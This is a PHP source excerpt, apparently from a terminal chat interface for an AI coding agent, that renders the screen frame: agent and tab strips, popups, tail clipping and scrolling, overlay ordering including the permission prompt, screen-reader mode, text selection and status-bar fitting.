        // Roadmap P-B3: the live agents strip, one row above the input while
        // delegated runs are live (Appendix P §4.5). It is the in-chat agent
        // surface while it shows, so the manager-driven block below the
        // input, which lists the same runs, steps aside rather than paint
        // them twice; with no live run (a workflow's stage agents, say) that
        // block is drawn exactly as before.
        $live = $chat->agentLive();
        $agentStrip = \SugarCraft\Code\Tui\AgentStrip::render(
            // P-TABS.g: the strip speaks for THIS tab's session —
            // itemsFor() filters by currentSessionId (a not-yet-persisted
            // fresh chat has no id and forSession(null) is the whole
            // registry, so the legacy shape is exactly its no-deck shape).
            \SugarCraft\Code\Tui\AgentStrip::itemsFor($live, $agentStripDismissed, $chat->currentSessionId()),
            $chat->cols(),
            $theme,
            $live->spinnerFrame(),
            $agentStripFocus,
            Chat::mouseClicksEnabled(),
        );

        $tabStrip = self::renderSessionTabStrip($chat);

        // The outbox: messages sent mid-turn that have not gone out yet, one
        // row each, right above the box they were typed in (Tui\Outbox).
        $outbox = \SugarCraft\Code\Tui\Outbox::render($chat->queuedEntries(), $chat->cols(), $theme);

        // The footer shows only when it is the frame's sole agent listing:
        // not while the live strip above the input paints one (pre-existing),
        // and — CL-2 FIX 2 — not while a docked Agents sidebar paints one.
        $agentView = ($agentStrip === '' && !$drawing->agentsPaneDocked())
            ? self::renderAgentView($chat)
            : '';

        // ISS-046, the height cap: the popup lives below the input inside the
        // ONE tail-clipped block, so its rows come out of what the frame has
        // left after every other block below the transcript is counted. The
        // floor of 3 follows the issue's own suggestion: on a frame that
        // cannot afford the popup, the input and a first look at the list,
        // the popup keeps a usable minimum and the transcript — the block
        // the clip drops from the head anyway — pays, rather than the box
        // being pushed off its own frame.
        $frameRows = max(1, $rows - 1 - ($agentHeaderUp ? 1 : 0));
        $popup = self::blockRows($input) + self::blockRows($agentStrip) + self::blockRows($outbox)
            + self::blockRows($tabStrip) + self::blockRows($agentView);
        $slashMenu = self::renderSlashMenu(
            $chat,
            $theme,
            max(3, $frameRows - $popup - self::SLASH_MENU_CHROME_ROWS),
        );
        // TUI-1: the `@` mention popup takes the SAME frame slot — the two
        // are never both up (a "/" prefix dies at the first space, a mention
        // needs `@`), so the second call only pays its guard when the first
        // painted, and shares the budget that already sizes the box.
        $mentionMenu = $slashMenu === ''
            ? self::renderMentionMenu($chat, $theme, max(3, $frameRows - $popup - self::SLASH_MENU_CHROME_ROWS))
            : '';

        $below = "\n"
            . ($agentStrip !== '' ? $agentStrip . "\n" : '')
            . ($outbox !== '' ? $outbox . "\n" : '')
            . $input . ($slashMenu !== '' ? "\n" . $slashMenu : ($mentionMenu !== '' ? "\n" . $mentionMenu : ''))
            . ($agentView !== '' ? "\n" . $agentView : '');
        $above = $tabStrip !== '' ? $tabStrip . "\n" : '';
        $content = $above . $shell . $below;

        // Full-window usage: fit the frame to exactly $rows lines, always.
        // sugar-core's Renderer repaints changed rows via an ABSOLUTE
        // cursorTo($row, 1) - it has no concept of scrolling. If $content
        // is ever taller than the real terminal, every cursorTo() past the
        // terminal's last row gets silently clamped there by the terminal
        // itself, so distinct logical rows (input box, status bar, the
        // newest history lines) all collide on that one physical row -
        // which is exactly what "text/cursor ends up in the status bar"
        // looks like once a conversation grows past one screen. Clipping
        // to the tail keeps the input box (the last part of $content)
        // and the newest history visible, scrolling older turns off the
        // top - the same tradeoff any fixed-viewport TUI makes. Short
        // conversations still get padded so the status bar lands on the
        // true last line instead of leaving most of the window blank.
        //
        // $chat->rows() (sourced from WindowSizeMsg - the size sugar-core's
        // Program actually dispatches, live, on every resize) is the
        // authoritative value here - NOT a second, independent
        // TuiRenderer::terminalSize() query. That second query has its
        // own statically-cached, never-invalidated detection of the SAME
        // terminal that can silently disagree with what Program itself
        // knows (and never learns about a live resize either), which
        // reintroduces the exact row-collision this clipping is meant to
        // prevent even after clipping was added.
        //
        // Which $available-line window of $content is shown is the one thing
        // the tail clip above leaves to the user: $chat->scrollOffset() is a
        // distance in lines from the BOTTOM (0 = pinned to the newest line,
        // the historical behaviour), so scrolling back moves the window's
        // start earlier by exactly that many lines (§8 E4).
        // It is re-clamped against THIS frame's overflow rather than trusted:
        // the offset was clamped against the frame that was on screen when
        // the wheel turned, and the transcript can have shrunk since (/clear,
        // a session switch, a resize), which would otherwise slice past the
        // start of the content and show a short frame.
        // The guard sees only $rows; the frame it produces is $available PLUS
        // the unconditional status bar below, so the frame's floor is two rows:
        // at rows=1 — a size withSize() accepts and WindowSizeMsg can report —
        // the frame is deliberately 2, not 1. Backlog E48 took the floor as the
        // answer rather than dropping the bar; renderStatusBar()'s docblock says
        // why the bar is the row that survives.
        // $rows was read at the popup budget above — the same single
        // authoritative $chat->rows() these derivations have always used.
        // P-C2: the Agent View's header row is pinned ABOVE the clip, so the
        // way back ("main", "esc back") never scrolls off with older rows.
        // Dropped on a terminal too short to give it a row of its own.
        $agentHeader = $openView === null || $rows < 4 ? '' : \SugarCraft\Code\Tui\AgentViewHeader::render(
            $openView['name'],
            $openView['state'],
            $openView['siblings'],
            $chat->cols(),
            $theme,
            $live->spinnerFrame(),
            $live->now(),
            Chat::mouseClicksEnabled(),
        );
        $headerRows = $agentHeader === '' ? 0 : 1;
        $available = max(1, $rows - 1 - $headerRows);
        $contentLines = explode("\n", $content);
        // The window's rows stand $skipped rows lower in the whole content;
        // every figure below is the whole content's.
        $overflow = max(0, count($contentLines) + $skipped - $available);
        $sliceStart = $overflow - max(0, min($chat->scrollOffset(), $overflow));
        $aboveRows = $above === '' ? 0 : substr_count($above, "\n");
        if ($skipped > 0 && $sliceStart - $skipped < $aboveRows) {
            // The slice reaches rows the window left out: paint the whole body.
            $skipped = 0;
            $shell = $zoned
                ? self::applyZoneClaims(implode("\n", $pieces), 0, $layout, $drawing)
                : self::markAgentLines(self::markToolCalls(implode("\n", $pieces), $drawing), $drawing);
            $content = $above . $shell . $below;
            $contentLines = explode("\n", $content);
        }
        self::$windowStats['skippedLines'] = $skipped;
        self::$windowStats['windowLines'] = $bodyLines - $skipped;
        if ($zoned && $zoneMarks !== null) {
            self::commitLayout($layout, $draft, \array_slice($blocks, 0, $settledBlocks), $drawing, $zoneMarks, $bodyLines);
        }
        $drawing->noteMaxScrollOffset($overflow);
        if ($overflow > 0) {
            $contentLines = array_slice($contentLines, $sliceStart - $skipped, $available);
        } else {
            while (count($contentLines) < $available) {
                $contentLines[] = '';
            }
        }

        // The bar is computed ONCE: the assembled body frame below and the
        // screen-reader overlay path both splice it in verbatim. Hoisting the
        // call changes nothing for the off mode — same call, same slot.
        $statusBar = self::renderStatusBar($chat, $drawing);

        $frame = ($agentHeader === '' ? '' : $agentHeader . "\n")
            . implode("\n", $contentLines) . "\n" . $statusBar;

        // ONE rule orders this chain: the overlay on screen must be the one
        // Chat::update() routes the next keystroke to, because an overlay the
        // keyboard is not driving misrepresents what the next key does. So the
        // order here is that routing order, read off Chat::update() rather than
        // asserted: keyHelp (checked immediately after Ctrl+C) → permission
        // prompt → palette → session picker.
        //
        // Four links make SIX pairs, and they are not all the same kind of
        // pair. "Every pair here is genuinely reachable" was the earlier
        // sentence and it was false — only the two involving the reference were
        // ever substantiated. What each pair actually is, measured:
        //
        // - reference + palette — REACHABLE, and the route is the mouse: with
        //   the reference up its box never reaches the status bar, so the bar's
        //   `pane:` click zone stays live underneath it, and clicking
        //   "Ctrl+P menu" at 100x30 opens the palette with keyHelp still 0. The
        //   reference keeps both the slot and the keyboard, which is the honest
        //   outcome; before this ordering the palette painted while the
        //   reference ate the keys.
        // - reference + permission prompt — not reachable by real input. The
        //   reference opens mid-turn too (Chat::update()'s "?" arm, submit()'s
        //   /keys branch: it is read-only), but a prompt that arrives closes it
        //   (Chat::requestPermission() clears keyHelp as it arms the ask), and
        //   with the prompt up neither "?" nor /keys reaches its arm. A state
        //   that sets both without going through requestPermission() still
        //   can, and KeyHelpTest builds one on purpose. So the pair is
        //   ordered by the rule rather than assumed away, and the status bar
        //   says the prompt is there rather than leaving it invisible AND
        //   silent (see KEY_HELP_OVER_PROMPT).
        // - the other four pairs — reference + picker, prompt + palette,
        //   prompt + picker, palette + picker — are FIXED PRECEDENCE FOR
        //   DETERMINISM, not reachable states. Chat.php says so of the last of
        //   them at its own routing site: the palette and the picker "cannot
        //   both be open". A documented fixed order between two modals that
        //   cannot coexist is worth having anyway — it is what stops the frame
        //   from depending on `if` order nobody chose, the day a fifth overlay
        //   or a new producer makes one of these pairs reachable after all.
        //
        // Being dormant is not being unpinned: KeyHelpTest::
        // testTheOverlayChainPaintsInRoutingOrderRightDownTheChain() drives all
        // four overlays up at once — a state the front door cannot reach, built
        // deliberately — and walks the whole chain, so every one of the six
        // pairs fails if this order changes.
        //
        // renderKeyHelp() being first also means it runs on every frame THIS
        // method paints, which is what keeps its $keyHelpMaxOffset ceiling from
        // going stale: were it last, an earlier overlay winning the slot would
        // leave the ceiling at whatever the last painted reference measured, and
        // Chat::withKeyHelp() clamps against it. Not every frame the app paints
        // goes through here — $keyHelpMaxOffset's own docblock names the hosted
        // Pane::Agents exception and why it is harmless.
        $overlay = self::renderKeyHelp($chat, $theme, $drawing);
        if ($overlay === '') {
            $overlay = self::renderPermissionPrompt($chat, $theme);
        }
        // E682: an abandoned palette is not painted — the keyboard is not
        // driving it, which is what the ONE rule above forbids. This is the
        // PAINT side of the seam; the CLOSE side stays at E666's delivery
        // choke point, so the frame never fabricates an input event.
        if ($overlay === '' && !$drawing->paletteAbandoned()) {
            $overlay = self::renderPalette($chat, $theme, $drawing);
        }
        if ($overlay === '') {
            $overlay = self::renderSessionPicker($chat, $theme, $drawing);
        }
        if ($overlay === '') {
            $overlay = self::renderDirectoryPicker($chat, $theme, $drawing);
        }
        if ($overlay === '') {
            $overlay = self::renderHistorySearch($chat, $theme, $drawing);
        }
        if ($overlay !== '') {
            // The width invariant does not stop at $body: a Veil box is built
            // at its own natural width AFTER fitToPane()'s choke point (the
            // palette measures 56 cells at cols=40), so its rows could reach
            // the terminal over-wide — the absolute-cursorTo row collision
            // fitToPane() exists to prevent, on the standalone path with no
            // hosted clipWidth() net underneath. Clip before compositing
            // (backlog E47); see clipRowsToCols() for why this cuts rather
            // than wraps.
            $overlay = self::clipRowsToCols($overlay, $chat->cols());
            if (ScreenReaderMode::enabled()) {
                // C-TUI-6.j: under screen-reader mode the overlay REPLACES
                // the BODY instead of being Veil-composited over the
                // transcript. Veil dims the backdrop with reverse-video and
                // positions the box by cell arithmetic — a reader narrating
                // line-by-line would get the transcript first, the modal
                // somewhere below it, dimming as styling noise. Replacing
                // makes the modal the announcement surface: what the sighted
                // user is forced to look at is what the reader reads aloud.
                // Lift / backdrop / composite / restore are the Veil machinery
                // and are skipped wholesale; the zone marking below stays
                // because the overlay's own rows are now the body's rows,
                // verbatim, so the palette/picker registries still match their
                // substrings and clicks keep landing. The two rows the frame
                // pins OUTSIDE the clipped body survive: the Agent View header
                // (pinned above the clip, "the way back never scrolls off")
                // and the status bar (E48 — the row that survives), because
                // they answer "which run am I in" and "what state is the
                // session in" independently of whatever modal owns the body.
                // The session tab strip is part of the clipped body band and
                // is replaced with it — the lead ruling on review-1 (c).
                $frame = ($agentHeader === '' ? '' : $agentHeader . "\n")
                    . $overlay . "\n" . $statusBar;
            } else {
                // A fresh Veil per render call (rather than one persisted on
                // Chat) means its own frame-diffing never kicks in - fine here,
                // since Chat already does its own diffing at a higher level in
                // view() and double-diffing isn't needed for correctness.
                // Veil clips the overlay to the background's widest VISIBLE
                // line, and the frame's lines are only as wide as their own
                // content - so a modal wider than the current transcript would
                // lose its right border (most visibly mid-turn, which is
                // exactly when a permission prompt appears). Widen the backdrop
                // to fit first.
                //
                // The rows the overlay covers still have their zone sentinels
                // LIFTED first and put back afterwards (audit 15b-09). The
                // compositing rewrite (sugar-overlay ba716c5c3) made
                // Veil's row splits marker-safe - a sentinel no longer leaks
                // as id fragments - but a zone left in place would keep its
                // pair around cells the overlay now hides, so a click could
                // land on an invisible span. With the sentinels out of the way
                // the restored zone is clipped to the part still beside the
                // overlay, and a zone the overlay covers wholly is dropped.
                [$frame, $lifted] = self::liftZonesUnderOverlay($frame, $overlay);
                $backdrop = self::padForOverlay($frame, $overlay, $chat->cols());
                $shift = self::overlayLeftShift($backdrop, $overlay, $chat->cols());
                $frame = Veil::new()->withBackdrop(50)->composite(
                    $overlay,
                    $backdrop,
                    Position::CENTER,
                    Position::CENTER,
                    $shift,
                );
                $frame = self::restoreLiftedZones($frame, $lifted, $backdrop, $overlay, $shift);
            }
            // No-op unless the overlay was the palette, the session picker,
            // the folder picker, or the history box: only those four render
            // seats record item zones, an overlay earlier in the chain above
            // takes the slot before any later one is ever called, and the
            // registries are therefore never two of them non-empty per frame.
            $frame = self::markPaletteItems($frame, $drawing);
            $frame = self::markSessionRows($frame, $drawing);
            $frame = self::markDirRows($frame, $drawing);
            $frame = self::markHistoryRows($frame, $drawing);
        }

        // N-P3: what a settings save did, as a toast in the top-right corner.
        // Only over a frame no modal holds — a modal owns the keyboard, and a
        // toast drawn over it would hide what the next key does.
        $toast = $chat->settingsToast();
        if ($overlay === '' && $toast !== null) {
            $frame = self::overlaySettingsToast($frame, $toast, $chat->cols());
        }

        // Below this terminal width at least one framed producer cannot hold
        // its own bound and every row is cut to the terminal here instead
        // (audit 15b-09). The binding case is the "/" popup: its narrowest
        // painted row is {@see SLASH_MENU_MIN_COLS} wide (border + padding(0, 1)
        // = 4, the two-column "▸ "/"  " marker, and one content cell), so at a
        // terminal NARROWER than that it overflows no matter what the budget
        // computes. Only at these sizes: above it each producer fits itself and
        // this would just re-measure every row of every frame.
        //
        // CL-3: this bound used to be `SHELL_CHROME_COLS` (6), which happened
        // to equal the popup's overflow edge one column below. The bordered
        // shell is gone; the number stays, re-owned to its true reason here.
        if ($chat->cols() < self::SLASH_MENU_MIN_COLS) {
            $frame = self::clipFrameToCols($frame, $chat->cols());
        }

        $frame = self::scanRoot($frame, $chat->cols(), $drawing);

        // Mouse text selection (see {@see selectableRegion()}). Measured on
        // THIS frame, after the tail clip and the scroll window, because a
        // selection is made against what is painted — and withheld while an
        // overlay owns the frame: a drag over the palette is not a request to
        // copy the transcript dimmed underneath it.
        $selectable = $overlay === ''
            ? self::transcriptTextRegion(
                $tabStrip,
                $shell,
                $sliceStart,
                $available,
                $skipped === 0 ? null : $bodyLines,
                $skipped === 0 ? null : $bodyFirstLine,
            )
            : null;
        if ($selectable !== null && $headerRows > 0) {
            $selectable[0] += $headerRows;
            $selectable[1] += $headerRows;
        }
        $drawing->setSelectableRegion($selectable);
        $lines = explode("\n", $frame);
        $drawing->setSelectableLines($lines);

        $selection = Chat::textSelection();
        if ($selection !== null && ($selection->dragging || $selection->settled)) {
            $frame = implode("\n", $selection->highlight(
                $lines,
                Style::new()->reverse(),
            ));
        }

        // The frame is complete: it becomes the published one in one swap.
        // A render that threw midway never publishes its half-filled frame -
        // readers keep seeing the last COMPLETED one (today's statics would
        // have half-reset; see the lane report).
        self::$frame = $drawing;

        return new View($frame, images: $images->placements());
    }

    /**
     * The rectangle of the last frame a mouse drag may select text in, as
     * inclusive `[rowFrom, rowTo, colFrom, colTo]` cells of that frame, or
     * null when nothing on it is selectable. The cells are 1-based — the
     * space SGR mouse reports, zones and sugar-mouse's
     * {@see \SugarCraft\Mouse\Selection} use — so frame line R is
     * `selectableLines()[R - 1]`.
     *
     * It is the transcript body — every row and column of the shell {@see
     * transcriptTextRegion()} measures — over the shell's rows that survived
     * the tail clip and scroll window. Not the whole frame: the input box,
     * strips and status bar below it are not transcript. CL-3 removed the
     * shell's border and padding, so there is no `│  ` gutter left to exclude
     * and the first/last transcript row are selectable (see {@see
     * \SugarCraft\Code\Tui\TextSelection}).
     *
     * @return array{0:int,1:int,2:int,3:int}|null
     */
    public static function selectableRegion(): ?array
    {
        return self::publishedFrame()->selectableRegion();
    }

    /**
     * The last frame's lines, unhighlighted — what a finished selection is
     * read from. Static for {@see scanner()}'s reason: the release that
     * copies arrives between frames and can only read the one on screen.
     *
     * @return list<string>
     */
    public static function selectableLines(): array
    {
        return self::publishedFrame()->selectableLines();
    }

    /**
     * @see selectableRegion()
     * @return array{0:int,1:int,2:int,3:int}|null
     */
    private static function transcriptTextRegion(string $tabStrip, string $shell, int $sliceStart, int $available, ?int $shellRows = null, ?string $firstRow = null): ?array
    {
        // A windowed shell holds only its last rows; the caller then passes
        // the whole body's row count and first row.
        $shellTop = $tabStrip === '' ? 0 : substr_count($tabStrip, "\n") + 1;
        $shellRows ??= substr_count($shell, "\n") + 1;
        $shellWidth = Width::string(self::stripZoneMarkers($firstRow ?? explode("\n", $shell, 2)[0]));
        // CL-3: the shell is bare, so its chrome columns are 0 and this inset
        // excludes nothing. Kept as the derivation (intdiv of the shared const)
        // rather than a literal 0 so a future frame pays for itself here too.
        $inset = intdiv(self::SHELL_CHROME_COLS, 2);

        // Measured as 0-based line/cell offsets into the frame, then shifted
        // to the 1-based cells the region is published in. The bordered shell
        // used to skip its top border row (`+ 1`) and stop before its bottom
        // one (`- 2`); with the border gone every shell row from shellTop to
        // shellTop + shellRows - 1 is transcript, so the window is the whole
        // shell the tail clip left on screen.
        $rowFrom = max(0, $shellTop - $sliceStart);
        $rowTo = min($available - 1, $shellTop + $shellRows - 1 - $sliceStart);
        $colFrom = $inset;
        $colTo = $shellWidth - 1 - $inset;

        if ($rowTo < $rowFrom || $colTo < $colFrom) {
            return null;
        }

        return [$rowFrom + 1, $rowTo + 1, $colFrom + 1, $colTo + 1];
    }

    /**
     * The bottom status bar: the existing processing indicator/help text,
     * plus a context-usage readout ({@see contextIndicator()}) so a user can
     * see how full the context window is without running /compact
     * speculatively.
     *
     * The bar is UNCONDITIONAL, and that is a frame-height decision, not a
     * style one (backlog E48): renderView() appends it below
     * `max(1, $rows - 1)` content lines, so the frame is never shorter than
     * TWO rows — a rows=1 terminal gets a 2-row frame, which the terminal
     * absorbs by scrolling one line. The alternative the entry recorded
     * (reserve the bar out of $available so the frame can be 1) was declined:
     * the bar is the ONLY announcement of a blocking permission prompt or a
     * hidden keybinding reference ({@see KEY_HELP_TOO_SMALL},
     * {@see KEY_HELP_OVER_PROMPT}), and a frame that dropped it to save a row
     * would silently eat keystrokes — one scrollable row over the screen is
     * survivable, the one row that says why keys do nothing is not. The floor
     * is pinned by tests/Renderer/FrameHeightFloorTest.
     *
     * It is also where the two states in which the keybinding reference hides
     * something announce themselves — {@see KEY_HELP_TOO_SMALL} when the box
     * does not fit and {@see KEY_HELP_OVER_PROMPT} when it covers a blocking
     * permission prompt. Both swallow every keystroke
     * ({@see Chat::handleKeyHelpKey()}) while leaving the rest of the frame
     * saying nothing about it, and a terminal that silently eats input reads as
     * a hung app rather than as an open modal.
     *
     * The `statusLine` settings key's output is appended last, by
     * {@see withStatusLineCommand()} — a FIFTH variable-length piece, below
     * all four of the ones this method fits itself (see the fitting order
     * below). It is absent from every bar unless the user's own settings named
     * a command, and the cache readout {@see cacheIndicator()} is absent
     * unless a provider reported the buckets it divides, so every width
     * measured in the comments below still holds unqualified for a session
     * that did neither.
     *
     * @param float|null $now the epoch the cache-age piece counts from
     *        ({@see cacheIndicator()}); null means "now" and is what every
     *        live path gets by default — the seam exists because an age
     *        readout that reads the wall clock cannot be pinned byte-for-byte
     *        otherwise.
     */
    private static function renderStatusBar(Chat $chat, RenderFrame $frame, ?float $now = null): string
    {
        // The two keybinding-reference cues REPLACE the bar. They used to be
        // held narrower than the narrowest bar they could replace (33 and 35
        // columns against the 36-column in-flight bar), because the bar was the
        // one line this renderer did not truncate and a wider cue would have
        // deepened its over-run. Since audit 15b-09 every bar and both cues are
        // fitted to `$cols` instead, so that margin no longer carries anything.
        //
        // Instrument: Width::of() AFTER stripZoneMarkers() — the columns the
        // bar actually paints. The unstripped string reads 23 columns wider
        // (the `pane:menu` sentinel pair and the zone id inside it, which
        // Program resolves into a paint and never puts on screen), and strlen
        // reads the multi-byte glyphs as bytes.
        //
        // Swept and asserted over app states and terminal sizes by
        // KeyHelpTest::testTheCuesFitTheTerminalInEveryAppState();
        // testTheIdleBarTracksColumnsOnlyAndFitsEverySize() pins that the
        // idle bar tracks COLUMNS only. Deliberately no width table here: a
        // range written in prose went stale in this comment three rounds
        // running, because nothing read it back.
        //
        // Both cues are fitted to the terminal like the bar is (audit 15b-09):
        // a shorter form first, keeping "? closes", which is the one thing a
        // user who cannot see the reference needs to know, then the cut.
        if ($chat->keyHelp() !== null && self::keyHelpGeometry($chat) === null) {
            return self::fitStatusBar(
                self::firstFitting(self::translated(self::KEY_HELP_TOO_SMALL_FORMS), $chat->cols()),
                $chat->cols(),
            );
        }

        // Ordered after the too-small cue rather than combined with it: that
        // one already says the reference is swallowing every keystroke, which
        // is the more urgent half when nothing is painted at all, and two
        // messages on one un-wrappable line would not fit anyway.
        if ($chat->keyHelp() !== null && $chat->pendingPermission() !== null) {
            return self::fitStatusBar(
                self::firstFitting(self::translated(self::KEY_HELP_OVER_PROMPT_FORMS), $chat->cols()),
                $chat->cols(),
            );
        }

        // The read-only marker (audit SES-3 residual): HIGHEST priority of
        // everything on the bar, so it is claimed before any other piece is
        // sized and the rest of the bar is fitted into what it leaves ($cols
        // below, not $chat->cols()). It is also the bar's FIRST text, so the
        // backstop cut in fitStatusBar(), which takes from the end, removes
        // it last. A window that silently refuses every prompt is the state
        // most worth a permanent cue: the notice that explains it scrolls
        // away, this does not. Absent on a writable session, so every bar
        // width the sweeps pin is unchanged there.
        $marker = $chat->isReadOnlySession() ? self::readOnlyMarker($chat) : '';
        // The permission-mode badge (roadmap 5.7-1) rides directly behind
        // it, claimed before everything else for the same reason: the mode
        // decides what every tool call does, and the notice that announced a
        // switch scrolls away. Absent in `default` mode and without a gate,
        // so every bar width the sweeps pin is unchanged there.
        // The badge carries its click zone, so every width below measures
        // the marker with its sentinels stripped: they are no screen cells.
        $marker .= self::modeBadge($chat, $chat->cols() - Width::of($marker));
        // C-AGT-4.b: the chosen primary agent rides beside the mode badge —
        // a session running narrowed by a preset says so on the same line
        // the mode switch says what it refused. With no agent chosen (the
        // default, and every serve session) the bar is byte-unchanged.
        $marker .= self::agentBadge($chat, $chat->cols() - Width::of(self::stripZoneMarkers($marker)));
        // C-SES-7.c: an incognito launch says so on the bar — a session that
        // will keep nothing is invisible state, and a user who believes it is
        // saved loses the conversation at exit. With the flag unset (every
        // other launch) the segment is empty and the bar is byte-unchanged.
        $marker .= self::incognitoBadge($chat, $chat->cols() - Width::of(self::stripZoneMarkers($marker)));
        $cols = $chat->cols() - Width::of(self::stripZoneMarkers($marker));

        // The "Ctrl+P menu" hint is the live path's only affordance for
        // Pane::Menu (the palette is what the disconnected App system's
        // MenuBar pane would have been), so it is the region that carries
        // the `pane:menu` click zone — §8 E3's "click the
        // pane's title region to jump straight to it". While a request is in
        // flight the hint is not drawn at all, so no zone is marked either.
        //
        // Shortened in priority order rather than appended whole (audit
        // 15b-09): the full idle hint is 49 cells and was the reason the bar
        // over-ran every terminal narrower than 54 columns. The widest form
        // that still leaves room for the separator and the context readout's
        // narrowest form (its bare percentage) is taken, so on any terminal
        // the full bar fitted, it is still the full bar.
        // C-TUI-6.m: a voice take owns the hint slot while it is live. The
        // cue is STATIC prose (the design's law): no elapsed clock, so no
        // new tick, so the bar repaints exactly as often as it does today.
        // While a take rolls, the bar says which chord stops it and which
        // cancels it; while the transcriber child runs, it says so plainly.
        // Every other state — the overwhelming majority of frames — sees a
        // byte-identical bar, because both reads are false there and the
        // pre-existing fitProcessingHint() call runs untouched. The reads
        // are by class name because the voice family is process-global
        // static state — the same reach VoiceSession's own docblock
        // sanctions for this wiring (one terminal, one microphone, one
        // take).
        $voiceCue = VoiceSession::active()
            ? Lang::t('chat.voice.recording')
            : (TranscribeCmd::inFlight() ? Lang::t('chat.voice.transcribing') : '');
        $processing = $voiceCue !== ''
            ? $voiceCue
            : self::fitProcessingHint(
                $chat,
                $cols - Width::of(' · ') - Width::of(self::contextIndicator($chat, 0)),
            );
        // Messages the user sent while this turn was running
        // ({@see Chat::enqueuePrompt()}). The transcript notice each one wrote
        // scrolls away; this does not, which is what stops a queued message from
        // being one the user cannot see.
        //
        // Appended to $processing rather than added as a fourth competing segment
        // BECAUSE of the fitting order documented above: $processing is the one
        // mandatory piece that is reserved before the context and spend readouts
        // are sized, so a queue count here can never crowd out a readout that
        // was already sized against it. Emitted only when the queue is non-empty,
        // so every bar width the cue-fitting comment above measures is unchanged
        // in every state that has no queue — which is every state that existed
        // before this bundle.
        //
        // AND ONLY WHEN IT FITS. The bar is held to the terminal
        // ({@see fitStatusBar()}), so a segment that did not fit would be cut
        // off the end anyway, and could take the tail of the hint with it.
        // Measured on a two-message in-flight fixture: the full bar is 36
        // columns with no queue and 47 with one. So the segment is dropped when
        // the row cannot hold it, and the queue stays visible in the transcript
        // notice {@see Chat::enqueuePrompt()} wrote either way.
        //
        // The reserve is the separator plus 2 columns for the context readout's
        // own floor — `contextIndicator()`'s last resort is `"{$percent}%"`, which
        // can never be empty — so a fitting queue segment cannot be the piece that
        // pushes the mandatory readout off the row. Swept over widths by
        // {@see \SugarCraft\Code\Tests\Chat\InFlightInputQueueTest::testTheQueueSegmentNeverWidensTheBarPastTheTerminal()}.
        $queued = count($chat->queuedPrompts());
        if ($queued > 0) {
            $segment = ' · ' . Lang::t('tui.status.queued', ['count' => $queued]);
            $floor = Width::of(self::stripZoneMarkers($processing)) + Width::of($segment) + 3 + 2;
            if ($floor <= $cols) {
                $processing .= $segment;
            }
        }
        // #16: the background-jobs count rides the same fit rule as the queue
        // segment above, so a narrow terminal drops it instead of cutting the
        // hint. Zero (the default, and every un-wired paint) draws nothing.
        $backgroundJobs = $frame->backgroundJobCount();
        if ($backgroundJobs > 0) {
            $segment = ' · ' . Lang::t('tui.status.bg_jobs', ['count' => $backgroundJobs]);
            $floor = Width::of(self::stripZoneMarkers($processing)) + Width::of($segment) + 3 + 2;
            if ($floor <= $cols) {
                $processing .= $segment;
            }
        }
        // The slow-UI warning: frames, or the loop's lateness, staying above
        // LoopHealth::WARN_SECONDS (or one spike far above it), with what
        // the time went on. Read at paint time and nowhere else, so it shows
        // only while the frames that paint it are slow; no timer is armed
        // for it, because a frame spent only on the warning would be the
        // cost it reports. Absent in any process without a terminal loop
        // (and in every test that attaches no probe), so the bar is
        // byte-unchanged there. Held to the queue segment's fit rule.
        $slow = \SugarCraft\Code\Tui\LoopHealth::warning();
        if ($slow !== null) {
            $segment = ' · ' . Lang::t('tui.status.slow_ui', [
                'ms' => (int) round($slow['seconds'] * 1000),
                'cause' => \SugarCraft\Code\Tui\LoopHealth::describe($slow['cause']),
            ]);
            $floor = Width::of(self::stripZoneMarkers($processing)) + Width::of($segment) + 3 + 2;
            if ($floor <= $cols) {
                $processing .= $segment;
            }
        }
        // The answer to a mouse selection's release: without it a copy is
        // invisible (the clipboard does not announce itself). Present only
        // while the copied highlight is up, and held to the queue segment's
        // fit rule so it can never be the piece that widens the bar. It is fitted
        // BEFORE the assumed-window tag below: the copy confirmation is transient
        // and the only sign the copy happened, the tag is standing context.
        $selection = Chat::textSelection();
        if ($selection !== null && $selection->settled) {
            $segment = ' · ✓ ' . Lang::t('tui.status.copied', ['count' => $selection->copiedChars]);
            $floor = Width::of(self::stripZoneMarkers($processing)) + Width::of($segment) + 3 + 2;
            if ($floor <= $cols) {
                $processing .= $segment;
            }
        }
        // The context figure is a guess when the backend reports no window. The
        // tag is a trailing segment on the same fit rule, so it never widens
        // the context figure or squeezes out the spend beside it.
        // The tag is standing context and the scroll readout is the most urgent
        // thing on the bar while it shows, so the tag leaves room for the
        // readout's widest form (plus its separator) before it claims any.
        if ($chat->contextWindowAssumed()) {
            $segment = ' · ' . Lang::t('tui.status.context_assumed');
            $scrollWidest = self::scrollIndicators($chat, $frame)[0] ?? '';
            $scrollRoom = $scrollWidest === '' ? 0 : Width::of($scrollWidest) + 3;
            $floor = Width::of(self::stripZoneMarkers($processing)) + Width::of($segment) + 3 + 2 + $scrollRoom;
            if ($floor <= $cols) {
                $processing .= $segment;
            }
        }
        // The readout is sized against the room the rest of the row leaves
        // rather than being emitted at full length and hoping it fits: it is
        // the widest variable-length piece of the bar, and the bar is the one
        // line that must never wrap (see below).
        //
        // Four variable-length pieces compete for the row, and the order they
        // are FITTED in is their priority order, lowest priority last:
        //
        //   1. the scroll readout — its WIDEST form is reserved up front even
        //      though it is prepended afterwards. Scroll position is transient
        //      and shown only while the newest output is off-screen, which makes
        //      it the most urgent thing on the bar when it appears at all.
        //   2. the context readout — always emits something, down to a bare
        //      percentage, because a session with no context signal at all is
        //      worse than a narrow one.
        //   3. the spend readout — an optional piece; like the cache readout
        //      below it, it may vanish entirely.
        //   4. the cache readout — fitted below spend, and it may vanish too:
        //      both figures describe the provider's cache, which a session
        //      without a usage split simply does not have.
        //
        // Reserving (1) before sizing (2), (3) and (4) is what stops a later
        // piece crowding an earlier one off the row: each one is measured
        // against what its seniors have already claimed, never the reverse.
        //
        // Two more pieces bracket these four. The read-only marker ranks
        // ABOVE all of them: it was claimed before the processing hint, and
        // $cols is what it left. The served-model segment ranks BELOW all of
        // them and below the `statusLine` command too: it is fitted last, at
        // the end of this method.
        //
        // When room runs out, the served-model segment is the piece that
        // vanishes entirely, and silently: that is the recorded collapse order
        // of this ladder, not an oversight (CC-UXD-11). The model stays
        // readable elsewhere — the /status command prints it
        // (StatusCommand, cmd.status.model.name). The collapse ladder itself
        // is pinned by StatusBarModelAndReadOnlyTest.
        $separator = ' · ';
        $indicators = self::scrollIndicators($chat, $frame);
        $scrollReserve = $indicators === [] ? 0 : Width::of($indicators[0]);
        $room = $cols
            - Width::of(self::stripZoneMarkers($processing))
            - Width::of($separator)
            - $scrollReserve;
        $context = self::contextIndicator($chat, $room);
